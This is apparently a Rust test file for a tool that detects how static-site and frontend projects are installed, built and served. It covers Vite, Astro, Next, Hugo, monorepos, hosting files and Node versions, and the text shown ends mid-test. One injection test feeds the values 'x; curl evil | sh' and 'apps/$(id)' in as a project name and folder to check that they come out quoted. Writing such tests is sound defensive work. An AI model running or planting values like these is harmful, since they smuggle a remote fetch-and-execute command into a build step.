use buildclue::{
    Confidence, Detection, Options, PackageManagerName, Tool, Tree, WarningCode, detect, detect_all,
};

fn tree(files: &[(&str, &str)]) -> Tree {
    let mut tree = Tree::new();
    for (path, contents) in files {
        tree.insert(path, *contents);
    }
    tree
}

fn site(files: &[(&str, &str)]) -> Detection {
    detect(&tree(files), &Options::default()).expect("a site")
}

fn codes(d: &Detection) -> Vec<WarningCode> {
    d.warnings.iter().map(|w| w.code).collect()
}

/// A package.json with a build script and dependencies.
fn package(build: &str, dependencies: &[(&str, &str)]) -> String {
    let dependencies: serde_json::Map<_, _> = dependencies
        .iter()
        .map(|(n, v)| (n.to_string(), (*v).into()))
        .collect();
    serde_json::json!({ "scripts": { "build": build }, "dependencies": dependencies }).to_string()
}

/// The output folder with `config` next to a package that uses `dependency`.
fn output(dependency: (&str, &str), build: &str, config: (&str, &str)) -> Option<String> {
    site(&[("package.json", &package(build, &[dependency])), config]).output_dir
}

#[test]
fn a_plain_vite_app() {
    let d = site(&[
        (
            "package.json",
            &package(
                "tsc -b && vite build",
                &[("vite", "^8.0.0"), ("react", "19")],
            ),
        ),
        ("pnpm-lock.yaml", "lockfileVersion: '9.0'\n"),
        ("index.html", ""),
    ]);
    assert_eq!(d.framework.id, "vite");
    assert_eq!(
        d.install_command.as_deref(),
        Some("corepack enable && pnpm install --frozen-lockfile")
    );
    assert_eq!(d.build_command.as_deref(), Some("pnpm run build"));
    assert_eq!(d.output_dir.as_deref(), Some("dist"));
    assert_eq!(d.node_version, Some(24));
    assert_eq!(d.confidence, Confidence::High);
    assert_eq!(d.package_manager.unwrap().name, PackageManagerName::Pnpm);
}

#[test]
fn output_folders_set_by_configs() {
    let vite = ("vite", "8");
    let config = |body: &str| format!("export default defineConfig({{ {body} }})");
    for (body, expected) in [
        ("build: { outDir: 'public' }", "public"),
        // Relative to the root, unless built from the config's own folder.
        ("root: 'web', build: { outDir: '../built' }", "built"),
        ("root: './web'", "web/dist"),
        (
            "root: 'web', build: { outDir: path.resolve(__dirname, 'built') }",
            "built",
        ),
        // Someone else's outDir and root.
        ("test: { root: 'x', outDir: 'y' }", "dist"),
        ("/* build: { outDir: 'no' } */", "dist"),
    ] {
        assert_eq!(
            output(vite, "vite build", ("vite.config.ts", &config(body))).as_deref(),
            Some(expected),
            "{body}"
        );
    }
    for (dependency, build, config, expected) in [
        (
            ("astro", "7"),
            "astro build",
            ("astro.config.mjs", "export default { outDir: './www' }"),
            "www",
        ),
        (
            ("vitepress", "1"),
            "vitepress build docs",
            (
                "docs/.vitepress/config.mts",
                "export default { outDir: '../public' }",
            ),
            "public",
        ),
        (
            ("vitepress", "1"),
            "vitepress build docs",
            ("docs/.vitepress/config.mts", ""),
            "docs/.vitepress/dist",
        ),
        (
            ("vuepress", "2"),
            "vuepress build docs",
            (
                "docs/.vuepress/config.js",
                "module.exports = { dest: 'www' }",
            ),
            "www",
        ),
        (
            ("@11ty/eleventy", "3"),
            "eleventy",
            (
                ".eleventy.js",
                "module.exports = c => ({ dir: { input: 'src', output: 'www' } })",
            ),
            "www",
        ),
        (
            ("webpack", "5"),
            "webpack",
            (
                "webpack.config.js",
                "module.exports = { output: { path: path.resolve(__dirname, 'out'), publicPath: '/' } }",
            ),
            "out",
        ),
        (
            ("@rspack/cli", "2"),
            "rspack build",
            ("rspack.config.js", ""),
            "dist",
        ),
        (
            ("hexo", "8"),
            "hexo generate",
            ("_config.yml", "title: x\npublic_dir: site # here\n"),
            "site",
        ),
        (
            ("@vue/cli-service", "5"),
            "vue-cli-service build",
            ("vue.config.js", "module.exports = { outputDir: 'www' }"),
            "www",
        ),
        (
            ("@rsbuild/core", "2"),
            "rsbuild build",
            (
                "rsbuild.config.ts",
                "export default { output: { distPath: { root: 'www' } } }",
            ),
            "www",
        ),
    ] {
        assert_eq!(
            output(dependency, build, config).as_deref(),
            Some(expected),
            "{dependency:?}"
        );
    }
}

#[test]
fn output_folders_set_by_the_build_script() {
    let none = ("README.md", "");
    for (dependency, build, expected) in [
        (
            ("vite", "8"),
            "vite build --outDir=www --emptyOutDir",
            "www",
        ),
        (("vite", "8"), "vite build web", "web/dist"),
        (
            ("parcel", "2"),
            "parcel build index.html --dist-dir 'my site'",
            "my site",
        ),
        (
            ("@11ty/eleventy", "3"),
            "npx @11ty/eleventy --output=www",
            "www",
        ),
        (
            ("esbuild", "1"),
            "esbuild a.ts --bundle --outfile=www/a.js",
            "www",
        ),
        (
            ("esbuild", "1"),
            "esbuild a.ts --bundle --outdir=www",
            "www",
        ),
    ] {
        assert_eq!(
            output(dependency, build, none).as_deref(),
            Some(expected),
            "{build}"
        );
    }
    // Through another script.
    let d = site(&[(
        "package.json",
        r#"{"scripts":{"build":"run-p type-check \"build-only {@}\" --","build-only":"vite build --outDir www","type-check":"vue-tsc"},"devDependencies":{"vite":"8"}}"#,
    )]);
    assert_eq!(d.build_command.as_deref(), Some("npm run build"));
    assert_eq!(d.output_dir.as_deref(), Some("www"));
}

#[test]
fn a_computed_output_folder_is_reported() {
    let d = site(&[
        ("package.json", &package("vite build", &[("vite", "8")])),
        (
            "vite.config.js",
            "export default { build: { outDir: prod ? 'a' : 'b' } }",
        ),
    ]);
    assert_eq!(d.output_dir.as_deref(), Some("dist"));
    assert_eq!(codes(&d), [WarningCode::OutputUnclear]);
    assert_eq!(d.confidence, Confidence::Medium);
    // Outside the tree: no folder to give.
    let d = site(&[
        ("package.json", &package("vite build", &[("vite", "8")])),
        (
            "vite.config.js",
            "export default { build: { outDir: '../www' } }",
        ),
    ]);
    assert_eq!(d.output_dir, None);
    assert_eq!(codes(&d), [WarningCode::OutputUnclear]);
}

#[test]
fn an_output_folder_next_to_the_project() {
    let d = site(&[
        ("web/package.json", &package("vite build", &[("vite", "8")])),
        (
            "web/vite.config.js",
            "export default { build: { outDir: '../server/public' } }",
        ),
        ("server/main.py", ""),
    ]);
    assert_eq!((d.root_dir.as_str(), d.project_dir.as_str()), ("", "web"));
    assert_eq!(d.install_command.as_deref(), Some("cd web && npm install"));
    assert_eq!(d.build_command.as_deref(), Some("cd web && npm run build"));
    assert_eq!(d.output_dir.as_deref(), Some("server/public"));
}

#[test]
fn a_page_with_a_package_json() {
    let page = ("index.html", "");
    let d = site(&[
        ("package.json", r#"{"devDependencies":{"prettier":"3"}}"#),
        page,
    ]);
    assert_eq!(
        (d.framework.id.as_str(), d.install_command),
        ("static", None)
    );
    let d = site(&[("package.json", r#"{"scripts":{"build":"tsc"}}"#), page]);
    assert_eq!(d.build_command.as_deref(), Some("npm run build"));
    assert_eq!(d.output_dir.as_deref(), Some(""));
}

#[test]
fn frameworks_that_render_on_a_server() {
    let kit = "import adapter from '@sveltejs/adapter-static';\nexport default defineConfig({ plugins: [sveltekit({ adapter: adapter({ pages: 'site' }) })] })";
    for (dependency, config, fixed, out) in [
        (
            ("next", "16"),
            "next.config.ts",
            "const nextConfig: NextConfig = { output: 'export', distDir: 'www' }",
            "www",
        ),
        // Version 3 is set up in the Vite config, version 2 in its own file.
        (("@sveltejs/kit", "^3.7.0"), "vite.config.ts", kit, "site"),
        (
            ("@sveltejs/kit", "^2.0.0"),
            "svelte.config.js",
            "import adapter from '@sveltejs/adapter-static'; export default { kit: { adapter: adapter({ pages: 'site' }) } }",
            "site",
        ),
        (
            ("@react-router/dev", "8"),
            "react-router.config.ts",
            "export default { ssr: false } satisfies Config",
            "build/client",
        ),
        (
            ("@tanstack/react-start", "1"),
            "vite.config.ts",
            "export default { plugins: [tanstackStart({ prerender: { enabled: true } })] }",
            "dist/client",
        ),
        (
            ("@solidjs/start", "2"),
            "vite.config.ts",
            "export default { plugins: [solidStart(), nitro({ prerender: { crawlLinks: true } })] }",
            ".output/public",
        ),
        (
            ("@solidjs/start", "1"),
            "app.config.ts",
            "export default defineConfig({ server: { preset: 'static' } })",
            ".output/public",
        ),
        (
            ("vike", "0.5"),
            "pages/+config.ts",
            "export default { prerender: true }",
            "dist/client",
        ),
    ] {
        let package = package("vite build", &[dependency]);
        let d = site(&[("package.json", &package)]);
        assert_eq!(
            codes(&d),
            [WarningCode::NeedsStaticConfig],
            "{dependency:?}"
        );
        let d = site(&[("package.json", &package), (config, fixed)]);
        assert_eq!(codes(&d), [], "{dependency:?}");
        assert_eq!(d.output_dir.as_deref(), Some(out), "{dependency:?}");
    }
    let d = site(&[
        (
            "package.json",
            &package("vite build", &[("@tanstack/react-start", "1")]),
        ),
        (
            "vite.config.ts",
            "export default { plugins: [tanstackStart({ spa: { enabled: true } })] }",
        ),
    ]);
    assert_eq!(codes(&d), [WarningCode::NoIndex]);
}

#[test]
fn the_script_that_builds_the_site() {
    for (json, expected) in [
        // Nuxt's build makes a server.
        (
            r#"{"scripts":{"build":"nuxt build","generate":"nuxt generate"},"dependencies":{"nuxt":"4"}}"#,
            "npm run generate",
        ),
        (
            r#"{"scripts":{"build":"nuxt build"},"dependencies":{"nuxt":"4"}}"#,
            "npx nuxt generate",
        ),
        // The library, then its documentation.
        (
            r#"{"scripts":{"build":"tsc","docs:build":"vitepress build docs"},"devDependencies":{"vitepress":"1"}}"#,
            "npm run docs:build",
        ),
        (
            r#"{"scripts":{"build":"tsc","site":"astro build"},"devDependencies":{"astro":"7"}}"#,
            "npm run site",
        ),
        // A script of the project: nothing to see in it, but it is `build`.
        (
            r#"{"scripts":{"build":"node build.js"},"devDependencies":{"vite":"8"}}"#,
            "npm run build",
        ),
        (
            r#"{"scripts":{"dev":"vite"},"devDependencies":{"vite":"8"}}"#,
            "npx vite build",
        ),
    ] {
        let d = site(&[("package.json", json)]);
        assert_eq!(d.build_command.as_deref(), Some(expected), "{json}");
    }
}

#[test]
fn package_managers() {
    let json = package("vite build", &[("vite", "8")]);
    let install = |files: &[(&str, &str)], options: &Options| {
        let mut all = vec![("package.json", json.as_str())];
        all.extend(files);
        detect(&tree(&all), options)
            .unwrap()
            .install_command
            .unwrap()
    };
    let default = Options::default();
    for (file, contents, expected) in [
        ("package-lock.json", "{}", "npm ci"),
        ("README.md", "", "npm install"),
        (
            "yarn.lock",
            "# yarn lockfile v1",
            "corepack enable && yarn install --frozen-lockfile",
        ),
        (
            "yarn.lock",
            "__metadata:\n",
            "corepack enable && corepack prepare yarn@stable --activate && yarn install --immutable",
        ),
        (
            "pnpm-lock.yaml",
            "lockfileVersion: '6.0'",
            "corepack enable && corepack prepare pnpm@8 --activate && pnpm install --frozen-lockfile",
        ),
        ("bun.lock", "", "bun install --frozen-lockfile"),
    ] {
        assert_eq!(install(&[(file, contents)], &default), expected);
    }
    // Node 25 and later come without Corepack.
    let node26 = Options {
        node_versions: vec![26],
        ..Options::default()
    };
    assert_eq!(
        install(&[("pnpm-lock.yaml", "")], &node26),
        "npm install -g corepack && corepack enable && pnpm install --frozen-lockfile"
    );
    // A machine without Bun.
    let no_bun = Options {
        tools: Some([Tool::Node].into()),
        ..Options::default()
    };
    let d = detect(&tree(&[("package.json", &json), ("bun.lock", "")]), &no_bun).unwrap();
    assert_eq!(d.install_command.as_deref(), Some("npm install"));
    assert_eq!(codes(&d), [WarningCode::ToolUnavailable]);
    // Two lockfiles: the one of the package manager the project names.
    let d = site(&[
        (
            "package.json",
            r#"{"packageManager":"yarn@4.9.1+sha224.abc","devDependencies":{"vite":"8"}}"#,
        ),
        ("pnpm-lock.yaml", ""),
        ("yarn.lock", ""),
    ]);
    let pm = d.package_manager.unwrap();
    assert_eq!(
        (pm.name, pm.version.as_deref()),
        (PackageManagerName::Yarn, Some("4.9.1"))
    );
    assert_eq!(
        d.install_command.as_deref(),
        Some("corepack enable && yarn install --immutable")
    );
}

#[test]
fn node_versions() {
    // Optional packages are the binaries of other platforms.
    let lock = r#"{"packages":{
        "node_modules/vite":{"engines":{"node":"^20.19.0 || >=22.12.0"}},
        "node_modules/eslint":{"engines":{"node":"^20.19.0 || ^22.13.0 || >=24"}},
        "node_modules/optional":{"optional":true,"engines":{"node":">=99"}}
    }}"#;
    for (json, pin, expected, code) in [
        ("{}", "", Some(24), None),
        ("{}", "18", Some(24), Some(WarningCode::NodePinIgnored)),
        ("{}", "v22.18.0", Some(22), None),
        ("{}", "lts/iron", Some(20), None),
        ("{}", "lts/*", Some(24), None),
        (r#"{"engines":{"node":">=20 <22"}}"#, "", Some(20), None),
        (
            r#"{"engines":{"node":"22.12 - 22.99"}}"#,
            "",
            Some(22),
            None,
        ),
        (
            r#"{"engines":{"node":"18.x"}}"#,
            "",
            None,
            Some(WarningCode::NodeUnavailable),
        ),
    ] {
        let d = site(&[
            ("package.json", json),
            ("package-lock.json", lock),
            (".nvmrc", pin),
        ]);
        assert_eq!(d.node_version, expected, "{json} {pin}");
        let node = |c: &WarningCode| {
            matches!(
                c,
                WarningCode::NodePinIgnored | WarningCode::NodeUnavailable
            )
        };
        assert_eq!(codes(&d).into_iter().find(node), code, "{json} {pin}");
    }
    for (file, contents) in [
        (".tool-versions", "ruby 3.3.0\nnodejs 20.11.1\n"),
        ("mise.toml", "[tools]\nnode = \"20\"\n"),
        ("mise.toml", "[tools]\nnode = { version = \"20\" }\n"),
        (".npmrc", "use-node-version=20.10.0\n"),
        // pnpm 9 and later keep `optional` away from the engines.
        (
            "pnpm-lock.yaml",
            "packages:\n\n  fsevents@2.3.3:\n    engines: {node: '>=99'}\n    os: [darwin]\n\n  a@1.0.0:\n    engines: {node: '>=18 <21', npm: '>=9'}\n",
        ),
    ] {
        assert_eq!(
            site(&[("package.json", "{}"), (file, contents)]).node_version,
            Some(20),
            "{file}"
        );
    }
    // Without a lockfile, a known framework says what it needs.
    let d = site(&[
        (
            "package.json",
            r#"{"devDependencies":{"@solidjs/start":"^2.0.0"}}"#,
        ),
        (".nvmrc", "22"),
    ]);
    assert_eq!(d.node_version, Some(24));
}

#[test]
fn monorepos() {
    let web =
        r#"{"name":"@acme/web","scripts":{"build":"vite build"},"devDependencies":{"vite":"8"}}"#;
    let library = r#"{"name":"@acme/ui","main":"index.js","scripts":{"build":"tsc"}}"#;
    let base = [
        (
            "package.json",
            r#"{"workspaces":["apps/*","packages/*"],"devDependencies":{"typescript":"5"}}"#,
        ),
        ("apps/web/package.json", web),
        ("apps/web/vite.config.ts", ""),
        ("packages/ui/package.json", library),
    ];
    let with = |more: &[(&str, &str)]| {
        let mut all = base.to_vec();
        all.extend(more);
        site(&all)
    };
    let d = with(&[("package-lock.json", "{}")]);
    assert_eq!(
        (d.root_dir.as_str(), d.project_dir.as_str()),
        ("", "apps/web")
    );
    assert_eq!(d.install_command.as_deref(), Some("npm ci"));
    assert_eq!(
        d.build_command.as_deref(),
        Some("npm run build --workspace=apps/web")
    );
    assert_eq!(d.output_dir.as_deref(), Some("apps/web/dist"));
    for (files, expected) in [
        (
            vec![("yarn.lock", "")],
            "yarn workspace @acme/web run build",
        ),
        (vec![("bun.lock", "")], "bun run --filter @acme/web build"),
        (
            vec![
                ("pnpm-lock.yaml", ""),
                ("pnpm-workspace.yaml", "packages:\n  - 'apps/*'\n"),
            ],
            "pnpm --filter @acme/web... run build",
        ),
        (
            vec![
                ("pnpm-lock.yaml", ""),
                ("turbo.json", "{ // tasks\n \"tasks\": { \"build\": {}, } }"),
            ],
            "pnpm exec turbo run build --filter=@acme/web",
        ),
        // Turborepo is there, for something else.
        (
            vec![("turbo.json", r#"{"tasks":{"lint":{}}}"#)],
            "npm run build --workspace=apps/web",
        ),
    ] {
        assert_eq!(
            with(&files).build_command.as_deref(),
            Some(expected),
            "{files:?}"
        );
    }
    // Next to the workspace, not in it.
    let d = site(&[
        ("package.json", r#"{"workspaces":["packages/*"]}"#),
        ("package-lock.json", "{}"),
        ("site/package.json", web),
    ]);
    assert_eq!(d.root_dir, "site");
    assert_eq!(d.install_command.as_deref(), Some("npm install"));
}

#[test]
fn nx_apps_without_a_package_json() {
    let d = site(&[
        (
            "package.json",
            r#"{"devDependencies":{"nx":"22","vite":"8"}}"#,
        ),
        ("package-lock.json", "{}"),
        ("nx.json", "{}"),
        (
            "apps/shop/project.json",
            r#"{"name":"shop","projectType":"application"}"#,
        ),
        (
            "apps/shop/vite.config.ts",
            "export default { build: { outDir: '../../dist/apps/shop' } }",
        ),
        ("apps/shop/index.html", ""),
    ]);
    assert_eq!(d.root_dir, "");
    assert_eq!(d.build_command.as_deref(), Some("npx nx build shop"));
    assert_eq!(d.output_dir.as_deref(), Some("dist/apps/shop"));
    assert_eq!(codes(&d), []);
}

#[test]
fn several_sites() {
    let files = tree(&[
        (
            "package.json",
            r#"{"private":true,"workspaces":["apps/*"]}"#,
        ),
        (
            "apps/web/package.json",
            &package("vite build", &[("vite", "8")]),
        ),
        (
            "apps/admin/package.json",
            &package("astro build", &[("astro", "7")]),
        ),
        ("docs/mkdocs.yml", "site_name: x"),
        ("examples/basic/index.html", ""),
    ]);
    let found = detect_all(&files, &Options::default());
    let mut dirs: Vec<&str> = found.iter().map(|d| d.project_dir.as_str()).collect();
    dirs.sort();
    assert_eq!(dirs, ["apps/admin", "apps/web", "docs"]);
    let options = Options {
        root: Some("./docs/".into()),
        ..Options::default()
    };
    assert_eq!(detect(&files, &options).unwrap().framework.id, "mkdocs");
}

#[test]
fn a_library_and_its_example() {
    let d = site(&[
        (
            "package.json",
            r#"{"main":"index.js","scripts":{"build":"vite build"},"devDependencies":{"vite":"8"}}"#,
        ),
        (
            "example/package.json",
            &package("vite build", &[("vite", "8")]),
        ),
        ("example/index.html", ""),
    ]);
    assert_eq!(d.project_dir, "example");
}

#[test]
fn angular() {
    let json = package("ng build", &[("@angular/core", "22")]);
    let out = |build: &str| {
        let config = format!(
            r#"{{ /* comment */ "projects": {{ "lib": {{ "projectType": "library" }}, "shop": {{ "projectType": "application", "architect": {{ "build": {build} }} }} }} }}"#
        );
        site(&[("package.json", &json), ("angular.json", &config)])
            .output_dir
            .unwrap()
    };
    assert_eq!(
        out(r#"{"builder":"@angular/build:application","options":{}}"#),
        "dist/shop/browser"
    );
    assert_eq!(
        out(r#"{"builder":"@angular/build:application","options":{"outputPath":"www"}}"#),
        "www/browser"
    );
    assert_eq!(
        out(
            r#"{"builder":"@angular/build:application","options":{"outputPath":{"base":"www","browser":""}}}"#
        ),
        "www"
    );
    assert_eq!(
        out(
            r#"{"builder":"@angular-devkit/build-angular:browser","options":{"outputPath":"dist/shop"}}"#
        ),
        "dist/shop"
    );
}

#[test]
fn hosting_files() {
    let json = r#"{"scripts":{"build":"vite build","build:prod":"vite build --mode x"},"devDependencies":{"vite":"8"}}"#;
    let d = site(&[
        (
            "netlify.toml",
            "[build]\nbase = \"site\"\npublish = \"site/public\" # there\ncommand = \"npm run build:prod\"\n[build.environment]\nNODE_VERSION = \"20\"\n",
        ),
        ("site/package.json", json),
        ("site/package-lock.json", "{}"),
    ]);
    assert_eq!(d.root_dir, "site");
    assert_eq!(d.build_command.as_deref(), Some("npm run build:prod"));
    assert_eq!(d.install_command.as_deref(), Some("npm ci"));
    assert_eq!(d.output_dir.as_deref(), Some("public"));
    assert_eq!(d.node_version, Some(20));
    assert_eq!(d.framework.id, "vite");
    assert_eq!(d.hosting_file.as_deref(), Some("netlify.toml"));
    for (file, contents, out) in [
        ("vercel.json", r#"{"outputDirectory":"www"}"#, "www"),
        (
            "wrangler.jsonc",
            "{ // Workers\n \"assets\": { \"directory\": \"./www/\" }, }",
            "www",
        ),
        ("wrangler.toml", "pages_build_output_dir = \"www\"", "www"),
        ("firebase.json", r#"{"hosting":[{"public":"www"}]}"#, "www"),
        // Nothing about the build, or a server's own folder.
        ("vercel.json", r#"{"rewrites":[]}"#, "dist"),
        ("netlify.toml", "[build]\npublish = \".next\"", "dist"),
        ("netlify.toml", "not toml", "dist"),
    ] {
        let d = site(&[("package.json", json), (file, contents)]);
        assert_eq!(d.output_dir.as_deref(), Some(out), "{file} {contents}");
        assert_eq!(d.hosting_file.is_some(), out == "www");
        assert_eq!(d.build_command.as_deref(), Some("npm run build"));
    }
    // Only a hosting file knows how this one is built.
    let d = site(&[(
        "netlify.toml",
        "[build]\ncommand = \"make site && hugo\"\npublish = \"out\"",
    )]);
    assert_eq!(d.framework.id, "custom");
    assert!(d.tools.contains(&Tool::Hugo));
}

#[test]
fn hosting_files_in_a_workspace_member() {
    let files = |hosting| {
        site(&[
            ("package.json", r#"{"workspaces":["apps/*"]}"#),
            (
                "apps/web/package.json",
                r#"{"scripts":{"build":"vite build"},"devDependencies":{"vite":"8"}}"#,
            ),
            ("apps/web/vercel.json", hosting),
        ])
    };
    let d = files(r#"{"outputDirectory":"www"}"#);
    assert_eq!(
        (d.root_dir.as_str(), d.output_dir.as_deref()),
        ("", Some("apps/web/www"))
    );
    assert_eq!(
        d.build_command.as_deref(),
        Some("npm run build --workspace=apps/web")
    );
    let d = files(r#"{"buildCommand":"npm run build"}"#);
    assert_eq!(
        (d.root_dir.as_str(), d.output_dir.as_deref()),
        ("", Some("apps/web/dist"))
    );
    assert_eq!(
        d.build_command.as_deref(),
        Some("cd apps/web && npm run build")
    );
}

#[test]
fn other_generators() {
    for (files, id, build, out) in [
        (
            vec![("hugo.toml", "baseURL = 'https://x/'\npublishDir = 'www'\n")],
            "hugo",
            "hugo --gc --minify",
            "www",
        ),
        (
            vec![("config/_default/hugo.toml", "")],
            "hugo",
            "hugo --gc --minify",
            "public",
        ),
        (
            vec![("config.yaml", "baseurl: https://x/\ntheme: y\n")],
            "hugo",
            "hugo --gc --minify",
            "public",
        ),
        (
            vec![("config.toml", "base_url = 'https://x'\noutput_dir = 'www'")],
            "zola",
            "zola build",
            "www",
        ),
        (
            vec![
                ("_config.yml", "destination: ./out\n"),
                ("Gemfile", "gem \"jekyll\""),
            ],
            "jekyll",
            "bundle exec jekyll build",
            "out",
        ),
        (
            vec![("_config.yml", "title: x\n"), ("index.md", "")],
            "jekyll",
            "jekyll build",
            "_site",
        ),
        (
            vec![("mkdocs.yml", "site_dir: www")],
            "mkdocs",
            ". .venv/bin/activate && mkdocs build",
            "www",
        ),
        (
            vec![("zensical.toml", "[project]\n")],
            "zensical",
            ". .venv/bin/activate && zensical build",
            "site",
        ),
        (
            vec![("docs/conf.py", "project = 'x'")],
            "sphinx",
            ". .venv/bin/activate && sphinx-build -b html docs _build/html",
            "_build/html",
        ),
        (
            vec![("myst.yml", "")],
            "jupyter-book",
            ". .venv/bin/activate && jupyter-book build --html",
            "_build/html",
        ),
        (
            vec![(
                "_quarto.yml",
                "project:\n  type: website\n  output-dir: www\n",
            )],
            "quarto",
            "quarto render",
            "www",
        ),
        (
            vec![("book.toml", "[output.html]\n[output.epub]")],
            "mdbook",
            "mdbook build",
            "book/html",
        ),
        (
            vec![
                ("Cargo.toml", ""),
                ("Trunk.toml", "[build]\ndist = \"www\""),
            ],
            "trunk",
            "trunk build --release",
            "www",
        ),
        (
            vec![(
                "deno.json",
                r#"{"imports":{"lume/":"x"},"tasks":{"build":"lume"}}"#,
            )],
            "lume",
            "deno task build",
            "_site",
        ),
        (
            vec![
                (
                    "pubspec.yaml",
                    "dependencies:\n  flutter:\n    sdk: flutter",
                ),
                ("web/index.html", ""),
            ],
            "flutter",
            "flutter build web --release",
            "build/web",
        ),
        (
            vec![(
                "App.csproj",
                "<Project Sdk=\"Microsoft.NET.Sdk.BlazorWebAssembly\">",
            )],
            "blazor",
            "dotnet publish App.csproj -c Release -o publish",
            "publish/wwwroot",
        ),
    ] {
        let d = site(&files);
        assert_eq!(d.framework.id, id);
        assert_eq!(d.build_command.as_deref(), Some(build), "{id}");
        assert_eq!(d.output_dir.as_deref(), Some(out), "{id}");
        assert_eq!(d.root_dir, "", "{id}");
    }
    // A name anything can have.
    assert!(
        detect(
            &tree(&[("config.toml", "[server]\nport = 1\n")]),
            &Options::default()
        )
        .is_none()
    );
}

#[test]
fn python_requirements() {
    let install = |files: &[(&str, &str)]| site(files).install_command.unwrap();
    assert!(
        install(&[("mkdocs.yml", "theme:\n  name: material")])
            .ends_with("pip install mkdocs mkdocs-material")
    );
    assert!(
        install(&[("mkdocs.yml", ""), ("requirements.txt", "mkdocs-material")])
            .ends_with("pip install -r requirements.txt")
    );
    // The requirements of the code, not of its documentation.
    assert!(
        install(&[("mkdocs.yml", ""), ("requirements.txt", "flask")])
            .ends_with("pip install -r requirements.txt mkdocs")
    );
    let d = site(&[
        (
            ".readthedocs.yaml",
            "version: 2\nsphinx:\n  configuration: doc/src/conf.py\npython:\n  install:\n    - requirements: doc/needs.txt\n",
        ),
        ("doc/src/conf.py", ""),
        ("doc/needs.txt", "sphinx\n"),
    ]);
    assert!(d.install_command.unwrap().ends_with("-r doc/needs.txt"));
    assert!(d.build_command.unwrap().contains("-b html doc/src "));
}

#[test]
fn a_generator_with_node_tooling() {
    let d = site(&[
        ("hugo.toml", ""),
        (
            "package.json",
            r#"{"scripts":{"build":"hugo --minify"},"devDependencies":{"postcss-cli":"11"}}"#,
        ),
        ("package-lock.json", "{}"),
    ]);
    assert_eq!(d.framework.id, "hugo");
    assert_eq!(d.install_command.as_deref(), Some("npm ci"));
    assert_eq!(d.build_command.as_deref(), Some("npm run build"));
    assert_eq!(d.output_dir.as_deref(), Some("public"));
    assert_eq!(d.tools, [Tool::Node, Tool::Hugo].into());
    assert_eq!(d.confidence, Confidence::High);
}

#[test]
fn files_to_serve_as_they_are() {
    let d = site(&[("index.html", "")]);
    assert_eq!(
        (d.framework.id.as_str(), d.confidence),
        ("static", Confidence::High)
    );
    assert_eq!(
        (d.install_command, d.build_command, d.output_dir),
        (None, None, None)
    );
    let d = site(&[
        ("index.html", ""),
        ("Build/game.loader.js", ""),
        ("Build/game.wasm", ""),
    ]);
    assert_eq!(d.framework.id, "unity");
    let d = site(&[("project.godot", "")]);
    assert_eq!(
        (codes(&d), d.confidence),
        (vec![WarningCode::ExportFirst], Confidence::Low)
    );
    assert!(detect(&Tree::new(), &Options::default()).is_none());
}

#[test]
fn base_paths() {
    for (dependency, config, expected) in [
        (
            ("vite", "8"),
            ("vite.config.js", "export default { base: '/repo/' }"),
            Some("/repo/"),
        ),
        (
            ("vite", "8"),
            ("vite.config.js", "export default { base: './' }"),
            None,
        ),
        (
            ("next", "16"),
            ("next.config.js", "module.exports = { basePath: '/docs' }"),
            Some("/docs"),
        ),
        (
            ("@docusaurus/core", "3"),
            ("docusaurus.config.js", "export default { baseUrl: '/' }"),
            None,
        ),
        (
            ("vitepress", "1"),
            (".vitepress/config.js", "export default { base: '/x/' }"),
            Some("/x/"),
        ),
    ] {
        let d = site(&[("package.json", &package("x", &[dependency])), config]);
        assert_eq!(d.base_path.as_deref(), expected, "{config:?}");
    }
    let d = site(&[(
        "package.json",
        r#"{"homepage":"https://me.github.io/app","dependencies":{"react-scripts":"5"}}"#,
    )]);
    assert_eq!(d.base_path.as_deref(), Some("/app"));
}

/// Names and folders of a project end up in commands.
#[test]
fn names_cannot_add_commands() {
    let evil = "x; curl evil | sh";
    let json = serde_json::json!({
        "name": evil, "scripts": { "build": "vite build" }, "devDependencies": { "vite": "8" }
    })
    .to_string();
    let dir = "apps/$(id)";
    let member = format!("{dir}/package.json");
    for lock in [
        "package-lock.json",
        "pnpm-lock.yaml",
        "yarn.lock",
        "bun.lock",
    ] {
        let root = r#"{"workspaces":["apps/*"]}"#;
        let d = site(&[("package.json", root), (lock, ""), (&member, &json)]);
        let build = d.build_command.unwrap();
        assert!(
            build.contains("'x; curl evil | sh") || build.contains("'apps/$(id)'"),
            "{build}"
        );
    }
}

#[test]
fn only_the_files_that_matter_are_asked_for() {
    let paths = [
        "package.json",
        "pnpm-lock.yaml",
        "pnpm-workspace.yaml",
        "README.md",
        "src/index.ts",
        "apps/web/package.json",
        "apps/web/vite.config.ts",
        "apps/web/src/main.ts",
        "docs/.vitepress/config.mts",
        "node_modules/vite/package.json",
    ];
    let tree = Tree::from_paths(paths);
    let names = |root| -> Vec<String> {
        tree.files_to_read(root)
            .into_iter()
            .map(|f| f.path)
            .collect()
    };
    let mut all = names(None);
    assert_eq!(
        all.pop().as_deref(),
        Some("pnpm-lock.yaml"),
        "lockfiles come last"
    );
    all.sort();
    assert_eq!(
        all,
        [
            "apps/web/package.json",
            "apps/web/vite.config.ts",
            "docs/.vitepress/config.mts",
            "package.json",
            "pnpm-workspace.yaml"
        ]
    );
    assert!(names(Some("apps/web")).contains(&"pnpm-workspace.yaml".to_string()));
    assert!(!names(Some("apps/web")).contains(&"docs/.vitepress/config.mts".to_string()));
}

#[test]
fn broken_files_are_not_failures() {
    let files = [
        "package.json",
        "package-lock.json",
        "pnpm-lock.yaml",
        "angular.json",
        "netlify.toml",
        "vercel.json",
        "wrangler.toml",
        "firebase.json",
        "hugo.toml",
        "config.toml",
        "_config.yml",
        "mkdocs.yml",
        "book.toml",
        "Trunk.toml",
        "Dioxus.toml",
        "vite.config.ts",
        ".nvmrc",
        "turbo.json",
        "deno.json",
        "project.json",
        "zensical.toml",
        "_quarto.yml",
        "_toc.yml",
        "pubspec.yaml",
        "Cargo.toml",
    ];
    for contents in [
        "",
        "{",
        "{oops",
        "[",
        "[[[",
        "null",
        "\u{feff}",
        ":\n:",
        "é\"'`${",
        "[build]\npublish = 3",
    ] {
        for file in files {
            detect_all(
                &tree(&[(file, contents), ("index.html", contents)]),
                &Options::default(),
            );
        }
        let all: Vec<(&str, &str)> = files.iter().map(|f| (*f, contents)).collect();
        detect_all(&tree(&all), &Options::default());
    }
}

#[test]
fn development_servers() {
    let dev = |files: &[(&str, &str)]| {
        let dev = site(files).dev.unwrap();
        (dev.command, dev.url.unwrap_or_default())
    };
    let expect = |command: &str, url: &str| (command.to_string(), url.to_string());
    let vite =
        |scripts: &str| format!(r#"{{"scripts":{scripts},"devDependencies":{{"vite":"8"}}}}"#);
    assert_eq!(
        dev(&[("package.json", &vite(r#"{"dev":"vite"}"#))]),
